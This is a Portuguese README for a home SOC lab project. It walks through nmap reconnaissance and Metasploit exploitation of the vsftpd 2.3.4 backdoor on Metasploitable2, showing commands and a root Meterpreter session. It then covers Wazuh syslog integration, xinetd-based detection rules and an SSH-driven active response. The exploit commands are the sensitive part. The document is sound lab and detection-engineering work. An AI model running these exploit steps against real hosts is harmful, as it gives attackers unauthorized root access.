# 🎯 Home SOC Lab #2 — Exploração e Detecção do Backdoor vsftpd 2.3.4 (Metasploitable2 + Wazuh)

## 📌 Sobre o projeto

Segundo projeto prático do meu laboratório de cibersegurança, construído como continuidade do [Home SOC Lab #1 (SSH/RDP Brute-Force + Wazuh)](https://github.com/OlivattoDev/cybersecurity-portfolio/blob/main/lab-brute-force/README.md). Enquanto o primeiro projeto focou em **detecção de brute-force** contra um alvo Windows, este projeto explora um cenário diferente: a **exploração de uma vulnerabilidade real e documentada publicamente** (backdoor no vsftpd 2.3.4) contra um alvo Linux propositalmente vulnerável (Metasploitable2), a engenharia de detecção necessária para identificar esse ataque no Wazuh, e o fechamento do ciclo completo de SOC — **detectar, responder e recuperar** — com uma Active Response criativa, viável mesmo num alvo onde o agente Wazuh tradicional não consegue rodar.

Reaproveita a mesma rede isolada (`labsec`, `192.168.56.0/24`) e o mesmo Wazuh Manager do projeto anterior.

## 🎯 Objetivos

- Adicionar um alvo Linux deliberadamente vulnerável (Metasploitable2) ao laboratório
- Realizar reconhecimento de rede (nmap) a partir do Kali, como um atacante externo
- Explorar uma vulnerabilidade real e documentada (CVE-2011-2523 — backdoor do vsftpd 2.3.4) usando o Metasploit Framework
- Integrar a Metasploitable2 ao Wazuh Manager e lidar com as limitações de compatibilidade de um sistema legado (Ubuntu 8.04, 2008)
- Desenvolver uma regra de detecção customizada para o padrão de exploração observado, mapeada ao MITRE ATT&CK
- Implementar uma resposta automática (Active Response) ao ataque detectado, mesmo sem agente Wazuh funcional no alvo
- Documentar honestamente cada obstáculo técnico encontrado e a solução aplicada

## 🏗️ Arquitetura

```
┌───────────────────────────────────────────────────────────────┐
│                  Rede Interna VirtualBox "labsec"             │
│                      192.168.56.0/24                          │
│                                                               │
│   ┌──────────────┐   ┌──────────────┐   ┌───────────────────┐ │
│   │  Kali Linux  │   │ Wazuh Manager│   │  Metasploitable2  │ │
│   │ (Atacante)   │   │  (SIEM/XDR)  │   │  (Alvo vulneravel)│ │
│   │ 192.168.56.20│   │192.168.56.10 │   │  192.168.56.40    │ │
│   └──────────────┘   └──────────────┘   └───────────────────┘ │
│                                                               │
└───────────────────────────────────────────────────────────────┘
```

## 🧰 Stack e ferramentas utilizadas

| Ferramenta | Função |
| --- | --- |
| VirtualBox | Virtualização e isolamento de rede |
| Metasploitable2 | Alvo Linux deliberadamente vulnerável (Ubuntu 8.04) |
| Kali Linux | Máquina atacante |
| nmap | Reconhecimento de rede e serviços |
| Metasploit Framework | Exploração da vulnerabilidade (vsftpd backdoor) |
| Wazuh | SIEM/XDR — detecção e correlação de eventos |
| xinetd / syslog | Encaminhamento de logs do alvo legado pro Wazuh |

## ⚙️ 1. Preparação do ambiente

### Deploy da Metasploitable2

Download da imagem pronta (`.vmdk`) via SourceForge. VM criada no VirtualBox com 512MB RAM, disco apontando pro `.vmdk` extraído, adaptador de rede em **Rede Interna** (`labsec`).

### Configuração de IP estático

Sistema baseado em Ubuntu 8.04 (pré-netplan), configurado via `/etc/network/interfaces`:

```bash
auto eth0
iface eth0 inet static
    address 192.168.56.40
    netmask 255.255.255.0
```

```bash
/etc/init.d/networking restart
```

Login inicial na Metasploitable2

<img width="366" height="200" alt="m2-01-login-metasploitable2" src="https://github.com/user-attachments/assets/47dc2ac3-49b0-4083-a85c-9a8fa86fd531" />


Login inicial na Metasploitable2

IP estático (`192.168.56.40`) foi aplicado corretamente e a conectividade confirmada via `ping`:

Configuração de IP - IPv4 ativo, ping funcionando

<img width="400" height="202" alt="m2-02-ip-estatico-sucesso" src="https://github.com/user-attachments/assets/5e810d81-fa57-44df-8425-2e8949b12c05" />


Configuração de IP - IPv4 ativo, ping funcionando

Conectividade confirmada também a partir do Kali:

Ping do Kali para a Metasploitable2

<img width="588" height="193" alt="m2-03-ping-kali-metasploitable2" src="https://github.com/user-attachments/assets/651b8958-1f58-4a26-8632-d18f54794b5b" />


Ping do Kali para a Metasploitable2

### Acesso remoto via SSH

O OpenSSH do Kali (versão moderna) recusa conectar por padrão nos algoritmos antigos (`ssh-rsa`/`ssh-dss`) que o SSH da Metasploitable2 (2008) oferece. Contornado forçando o algoritmo legado:

```bash
ssh -oHostKeyAlgorithms=+ssh-rsa -oPubkeyAcceptedKeyTypes=+ssh-rsa msfadmin@192.168.56.40
```

## 🔍 2. Reconhecimento (Enumeração)

Scan completo de portas e versões, executado do Kali contra o alvo:

```bash
nmap -sV -sC -p- -T4 192.168.56.40 -oN metasploitable_scan.txt
```

Resultado revelou dezenas de serviços deliberadamente vulneráveis, entre eles:

| Porta | Serviço | Observação |
| --- | --- | --- |
| 21 | vsftpd 2.3.4 | Backdoor conhecido publicamente (CVE-2011-2523) |
| 23 | Telnet | Sem criptografia |
| 445/139 | Samba 3.0.20 | Múltiplas CVEs conhecidas |
| 3306 | MySQL 5.0.51a | Versão antiga |
| 6667/6697 | UnrealIRCd | Backdoor conhecido (CVE-2010-2075) |
| 8180 | Apache Tomcat | Credenciais padrão fracas |

Escolhido o **vsftpd 2.3.4** como alvo da exploração por ser o caso mais didático e amplamente documentado.

## 💥 3. Exploração — Backdoor vsftpd 2.3.4 (CVE-2011-2523)

Uma versão comprometida do código-fonte do vsftpd 2.3.4 foi distribuída publicamente com um backdoor: um login FTP com um nome de usuário terminando no caractere `:)` dispara a abertura de um shell de root na porta TCP 6200.

Exploração via Metasploit Framework (a partir do Kali):

```
msfconsole
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.56.40
set LHOST 192.168.56.20
run
```

Antes de definir o `LHOST`, o Metasploit recusa rodar o exploit (validação de opções obrigatórias):

Erro de validação - LHOST não definido

<img width="453" height="111" alt="m2-04-exploit-erro-lhost" src="https://github.com/user-attachments/assets/e6299ebc-31ac-4e5b-bff2-d6cf3021da9f" />


Erro de validação - LHOST não definido

Com `LHOST` corretamente configurado, o exploit funciona e abre uma sessão Meterpreter:

Exploit bem-sucedido - sessão Meterpreter aberta

<img width="450" height="355" alt="m2-05-exploit-sucesso-meterpreter" src="https://github.com/user-attachments/assets/75180a24-811a-4f80-8026-a8c5ef83cd93" />


Exploit bem-sucedido - sessão Meterpreter aberta

Resultado:

```
[+] 192.168.56.40:21 - Backdoor has been spawned!
[*] Meterpreter session opened (192.168.56.20:4444 -> 192.168.56.40:...)
meterpreter > getuid
Server username: root
```

Prova da exploração - shell root via backdoor do vsftpd

<img width="450" height="478" alt="m2-06-vsftpd-backdoor-root-shell" src="https://github.com/user-attachments/assets/e7cc8851-b1c7-4f7f-a752-a2c7accecf69" />


Prova da exploração - shell root via backdoor do vsftpd

Confirmado acesso root completo ao alvo através de uma única cadeia: serviço vulnerável identificado → exploit público conhecido → shell privilegiado.

## 🧩 4. Integração com o Wazuh — Limitação real de compatibilidade

### Tentativa 1: agente Wazuh completo (fracassou)

A Metasploitable2 roda Ubuntu 8.04 (2008), com uma versão de `glibc` muito mais antiga que a exigida pelos binários atuais do agente Wazuh (4.x). O pacote `.deb` até instala sem erro, mas o binário não executa:

```
/var/ossec/bin/manage_agents: /lib/tls/i686/cmov/libc.so.6: version `GLIBC_2.10' not found
```

**Achado técnico real**: nem todo sistema legado consegue rodar um agente de EDR/SIEM moderno — uma limitação prática relevante em ambientes corporativos com infraestrutura antiga.

### Solução: encaminhamento via syslog nativo

Como alternativa ao agente completo, configurado o encaminhamento de logs do sistema via `syslog` nativo (sem agente), usando a capacidade de recepção de `syslog` remoto do próprio Wazuh Manager.

**No Wazuh Manager** (`/var/ossec/etc/ossec.conf`):

```xml
<remote>
  <connection>syslog</connection>
  <port>514</port>
  <protocol>udp</protocol>
  <allowed-ips>192.168.56.40</allowed-ips>
</remote>
```

**Na Metasploitable2** (`/etc/syslog.conf`):

```
*.*     @192.168.56.10
```

Validado o funcionamento de ponta a ponta com `logger` de teste, confirmado no `archives.json` do manager com `"location":"192.168.56.40"`.

## 🕵️ 5. Detection Engineering — Capturando o rastro da exploração

### Problema: o vsftpd não loga a tentativa do backdoor

O exploit envia um comando `USER` malformado (com `:)`) e aborta a conexão antes do vsftpd completar seu próprio ciclo de log — diferente de um login normal completo, que é logado em detalhes. Resultado: **nenhum rastro no log do próprio vsftpd** para esse ataque específico.

### Solução: logar no nível do xinetd (antes do vsftpd)

Na Metasploitable2, o vsftpd roda via `xinetd` (não como serviço persistente — um processo novo nasce a cada conexão). O `xinetd` processa a conexão *antes* de repassar pro vsftpd, então habilitado o log de conexões nele:

`/etc/xinetd.d/vsftpd`:

```
log_on_success          += DURATION USERID
log_on_failure          += USERID
```

**Achado técnico #2**: essas diretivas sozinhas não bastam — o `/etc/xinetd.conf` precisa de uma linha `log_type` ativa (ela vem comentada por padrão, como mera documentação):

```
defaults
{
        log_type = SYSLOG daemon info
}
```

Com isso, toda tentativa de conexão FTP passou a gerar logs como:

```
xinetd[PID]: START: ftp
xinetd[PID]: EXIT: ftp duration=0(sec)
```

A exploração do backdoor gera um padrão muito específico: conexão aberta e fechada **quase instantaneamente** (`duration=0`), diferente de uma sessão FTP legítima.

### Regra de correlação

`/var/ossec/etc/rules/local_rules.xml`:

```xml
<rule id="100101" level="5">
  <match>EXIT: ftp</match>
  <description>Conexao FTP finalizada quase instantaneamente - padrao anormal (possivel sondagem/exploracao automatizada)</description>
  <mitre>
    <id>T1190</id>
  </mitre>
  <group>recon,</group>
</rule>

<rule id="100102" level="10" frequency="2" timeframe="5">
  <if_matched_sid>100101</if_matched_sid>
  <description>Multiplas conexoes FTP ultra-rapidas em sequencia - padrao compativel com exploracao automatizada do backdoor vsftpd 2.3.4 (CVE-2011-2523)</description>
  <mitre>
    <id>T1190</id>
  </mitre>
  <group>exploit,brute_force,</group>
</rule>
```

**Nota de engenharia**: optou-se por `<match>` (busca literal) em vez de um decoder customizado, após dois decoders falharem na validação de sintaxe do Wazuh — o motor `OS_Regex` do Wazuh não aceita `\d` dentro de `<prematch>`, nem alternância `(A|B)` do mesmo jeito que um regex PCRE tradicional aceitaria. Essa é uma particularidade real do Wazuh que vale documentar: nem todo padrão regex “óbvio” funciona da mesma forma nesse motor.

**Validado**: ambas as regras dispararam corretamente ao reexecutar o exploit, confirmado no `alerts.json` com `rule.id: 100101` e `100102`, MITRE `T1190` (Exploit Public-Facing Application) mapeado.

## 🛡️ 6. Active Response — Fechando o ciclo SOC completo

### O desafio: não existe agente, então não existe Active Response nativo

O Active Response tradicional do Wazuh depende do daemon `wazuh-execd` rodando **no agente** (no alvo), recebendo comandos do manager e executando a remediação localmente. Como confirmado na seção 4, a Metasploitable2 não consegue rodar nenhum binário moderno do agente Wazuh (`GLIBC_2.10' not found`) — incluindo o próprio `wazuh-execd`. Ou seja, o mecanismo padrão de Active Response **é estruturalmente impossível** nesse alvo, não apenas “não configurado”.

### Solução: Active Response executado no Manager, agindo remotamente via SSH

A alternativa projetada foi rodar a resposta ativa **no próprio Wazuh Manager** (`<location>local</location>`), com o script de resposta se conectando via SSH (chave, sem senha) até a Metasploitable2 para executar a remediação remotamente.

**Ação de remediação escolhida**: desabilitar temporariamente o serviço FTP vulnerável (alternando `disable = no/yes` em `/etc/xinetd.d/vsftpd` + restart do `xinetd`), e reabilitar automaticamente depois de um timeout — mesmo padrão conceitual do “bloqueio temporário com reativação” usado no [projeto 1](https://github.com/OlivattoDev/cybersecurity-portfolio/tree/main/lab-brute-force).

**Por que não bloquear o IP do atacante**: a detecção aqui é baseada em `syslog` (via `xinetd`), que não populam o campo `srcip` no alerta do Wazuh (diferente da detecção baseada em eventos do Windows no projeto 1). Sem IP de origem disponível no alerta, bloqueio por IP não é viável — daí a escolha por desabilitar o serviço em vez do atacante.

### 1. Acesso SSH sem senha (Manager → Metasploitable2)

Chave gerada no Manager e instalada na Metasploitable2 (usuário `msfadmin` — o `root` não tem senha utilizável para login):

```bash
ssh-keygen -f /root/.ssh/id_rsa_metasploitable
ssh-copy-id -i /root/.ssh/id_rsa_metasploitable.pub msfadmin@192.168.56.40
```

Alias configurado em `/root/.ssh/config` (com os mesmos parâmetros de compatibilidade legada usados na seção 1):

```
Host metasploitable2
    HostName 192.168.56.40
    User msfadmin
    IdentityFile /root/.ssh/id_rsa_metasploitable
    HostKeyAlgorithms +ssh-rsa
    PubkeyAcceptedKeyTypes +ssh-rsa
    StrictHostKeyChecking no
```

### 2. Script wrapper na Metasploitable2

`/usr/local/bin/toggle-ftp.sh` — recebe `disable`/`enable` e alterna o serviço:

```bash
#!/bin/bash
if [ "$1" == "disable" ]; then
    sed -i 's/disable[[:space:]]*=[[:space:]]*no/disable = yes/' /etc/xinetd.d/vsftpd
elif [ "$1" == "enable" ]; then
    sed -i 's/disable[[:space:]]*=[[:space:]]*yes/disable = no/' /etc/xinetd.d/vsftpd
fi
/etc/init.d/xinetd restart
```

Liberado via `sudoers` para rodar sem senha, restrito apenas a esse script (evita manipular `sed` complexo diretamente no `sudoers`):

```
msfadmin ALL=(root) NOPASSWD: /usr/local/bin/toggle-ftp.sh
```

A primeira tentativa de liberar isso diretamente no `sudoers` (com o `sed` completo embutido no `Cmnd_Spec`) deu errado de duas formas diferentes — primeiro uma colagem no `visudo` corrompeu a linha existente do grupo `admin`:

Linha do sudoers corrompida após colagem no visudo

E depois, mesmo com a linha isolada corretamente, o parser do `sudoers` ainda rejeitou a sintaxe por causa dos caracteres especiais do `sed`:

Foi esse problema que motivou a mudança para o script wrapper acima — uma solução bem mais simples e robusta.

### 3. Script de Active Response no Wazuh Manager

`/var/ossec/active-response/bin/toggle-ftp-metasploitable.sh`:

```bash
#!/bin/bash
LOCAL=$(dirname $0)
read INPUT_JSON
echo $INPUT_JSON

COMMAND=$(echo $INPUT_JSON | grep -o '"command":"[^"]*' | cut -d'"' -f4)

LOG_FILE="${LOCAL}/../../logs/active-responses.log"

if [ "$COMMAND" == "add" ]; then
    ssh metasploitable2 "sudo /usr/local/bin/toggle-ftp.sh disable" >> ${LOG_FILE} 2>&1
    echo "$(date) toggle-ftp-metasploitable.sh: FTP desabilitado na Metasploitable2 (resposta a exploracao detectada)" >> ${LOG_FILE}
elif [ "$COMMAND" == "delete" ]; then
    ssh metasploitable2 "sudo /usr/local/bin/toggle-ftp.sh enable" >> ${LOG_FILE} 2>&1
    echo "$(date) toggle-ftp-metasploitable.sh: FTP reabilitado na Metasploitable2 (fim do timeout)" >> ${LOG_FILE}
fi

exit 0
```

**Achado técnico importante**: o protocolo de Active Response do Wazuh exige que o script devolva (`echo`) a mensagem JSON recebida de volta para o `stdout`. É assim que o `wazuh-execd` identifica a chamada e consegue agendar a reversão automática (`delete`) após o timeout. Sem esse `echo`, o comando `add` executa normalmente, mas a entrada **nunca é registrada na lista de timeout** — o serviço fica desabilitado para sempre, sem reversão (confirmado via `wazuh-execd` em modo debug: `"Active response won't be added to timeout list. Message not received with alert keys..."`).

### 4. Configuração no `ossec.conf`

```xml
<command>
  <name>toggle-ftp-metasploitable</name>
  <executable>toggle-ftp-metasploitable.sh</executable>
  <timeout_allowed>yes</timeout_allowed>
</command>

<active-response>
  <command>toggle-ftp-metasploitable</command>
  <location>local</location>
  <rules_id>100102</rules_id>
  <timeout>120</timeout>
</active-response>
```

### 5. Validação end-to-end

Ciclo completo testado repetindo o exploit do vsftpd:

| Evento | Horário | Resultado |
| --- | --- | --- |
| Exploit disparado | 19:54:08 | Regra 100102 correlaciona e aciona a Active Response |
| FTP desabilitado | 19:54:09 | `nmap -p 21` → `closed` |
| Timeout de 120s expira | 19:56:09 | `execd` dispara o `delete` automaticamente |
| FTP reabilitado | ~19:58 | `nmap -p 21` → `open` novamente, sem intervenção manual |

Ciclo **Detectar → Responder → Recuperar** fechado de ponta a ponta, de forma totalmente automática.

## 🔧 Troubleshooting — Problemas reais enfrentados e resolvidos

1. **DNS falhando na Metasploitable2** — sem acesso à internet na rede isolada; resolvido baixando pacotes via Kali (com NAT temporário) e transferindo por `scp`.
2. **`nano` com erro “Error opening terminal: xterm-256color”** — resolvido com `export TERM=xterm` antes de editar arquivos.
3. **Agente Wazuh incompatível (`GLIBC_2.10' not found`)** — limitação real de sistema legado; contornado via encaminhamento `syslog`.
4. **`/etc/init.d/vsftpd: No such file or directory`** — vsftpd roda via `xinetd`, não como serviço `init.d` tradicional; reiniciado via `/etc/init.d/xinetd restart`.
5. **Exploit falhando com “backdoor listener port 6200 already open”** — processo de uma exploração anterior ainda ocupava a porta; resolvido identificando e finalizando o processo (`kill -9`) antes de repetir o teste.
6. **Log do vsftpd ausente para a tentativa do exploit** — vsftpd aborta a conexão antes de logar; contornado logando no nível do `xinetd`, que processa a conexão antes do vsftpd.
7. **`log_on_success`/`log_on_failure` configurados mas sem efeito** — faltava a diretiva `log_type` (vem comentada por padrão no `/etc/xinetd.conf`); habilitada explicitamente.
8. **Erros de sintaxe de regex nos decoders customizados** — o motor `OS_Regex` do Wazuh não suporta `\d` em `<prematch>` nem alternância `(A|B)` da forma esperada; resolvido simplificando a detecção via `<match>` literal na própria regra, sem necessidade de decoder customizado.
9. **`visudo` com erro de sintaxe ao liberar `sudoers`** — um comando `sed` complexo (com `[[:space:]]*`, `=`) diretamente no `Cmnd_Spec` quebrava o parser do `sudoers`; resolvido movendo a lógica para um script wrapper dedicado (`/usr/local/bin/toggle-ftp.sh`) e liberando no `sudoers` apenas o caminho desse script, sem caracteres especiais.
10. **Active Response executava o `add`, mas nunca revertia após o timeout** — causa raiz identificada via `execd.debug=2`: o script não devolvia (`echo`) a mensagem JSON de entrada para o `stdout`, então o `wazuh-execd` nunca registrava a entrada na lista de timeout (`"Message not received with alert keys"`). Resolvido adicionando `echo $INPUT_JSON` logo após o `read` no script.
11. **`execd` parou de processar novos comandos silenciosamente** — após duas execuções que falharam em se registrar corretamente na lista de timeout (problema #10), o `wazuh-execd` parou de processar **qualquer** novo disparo do mesmo comando (nem o log de recebimento aparecia mais) — um estado interno inconsistente, aparentemente causado pelas tentativas malsucedidas anteriores. Resolvido com um restart completo do serviço (`wazuh-control restart`), que limpou o estado e restaurou o funcionamento normal.

## ✅ Resultados e aprendizados

- Exploração completa de uma CVE real e documentada publicamente, com evidência de shell root
- Identificação e contorno de uma limitação real de compatibilidade entre ferramentas modernas de SIEM e sistemas legados
- Engenharia de detecção criativa: captura de um padrão de ataque mesmo quando o serviço-alvo não gera log suficiente, buscando a evidência numa camada diferente (xinetd em vez de vsftpd)
- Regra de correlação funcional, validada e mapeada ao MITRE ATT&CK (T1190)
- Experiência prática lidando com as particularidades e limitações do motor de regras do Wazuh
- Active Response funcional mesmo sem agente no alvo — resposta automática via SSH a partir do Manager, com ciclo completo de desabilitação e reativação automática validado de ponta a ponta
- Depuração de um problema sutil de protocolo (Active Response exige eco da mensagem de entrada) e de um estado interno inconsistente do `wazuh-execd`, ambos só identificáveis habilitando modo debug e lendo os logs linha a linha

## 🔜 Próximos passos

- [ ]  Explorar e detectar outras vulnerabilidades da Metasploitable2 (Samba, UnrealIRCd)

## 🔒 Segurança e limitações do laboratório

- Laboratório 100% isolado em rede interna VirtualBox, sem exposição externa
- Metasploitable2 é uma distribuição propositalmente vulnerável, criada apenas para fins educacionais — nunca deve ser exposta a redes de produção ou à internet
- A solução via `syslog` (sem agente completo) é adequada para este cenário de estudo, mas num ambiente corporativo real a ausência de agente completo reduz a visibilidade (sem monitoramento de integridade de arquivos, por exemplo)

## 📂 Estrutura do repositório

```
home-soc-lab-metasploitable2/
│
├── README.md
│
├── config/
│   ├── local_rules.xml
│   └── ossec-active-response.xml
│
├── scripts/
│   ├── toggle-ftp.sh                      (roda na Metasploitable2)
│   └── toggle-ftp-metasploitable.sh       (roda no Wazuh Manager)
│
└── screenshots/
    ├── 01-login-metasploitable2.png
    ├── 02-ip-estatico-sucesso.png
    ├── 03-ping-kali-metasploitable2.png
    ├── 04-exploit-erro-lhost.png
    ├── 05-exploit-sucesso-meterpreter.png
    ├── 06-vsftpd-backdoor-root-shell.png
```

## 📑 Evidências completas

Para o log bruto de todos os comandos e saídas validados durante o projeto, organizados por máquina (Kali, Wazuh Manager, Metasploitable2), veja [EVIDENCIAS-TERMINAL.md](https://github.com/OlivattoDev/cybersecurity-portfolio/blob/main/lab-metasploitable2/EVIDENCIAS-TERMINAL.md).

## 📚 Referências oficiais

- [CVE-2011-2523 - vsftpd 2.3.4 Backdoor](https://nvd.nist.gov/vuln/detail/CVE-2011-2523)
- [Wazuh Documentation](https://documentation.wazuh.com/)
- [MITRE ATT&CK - T1190: Exploit Public-Facing Application](https://attack.mitre.org/techniques/T1190/)
- [Metasploitable2 - Rapid7](https://docs.rapid7.com/metasploit/metasploitable-2/)
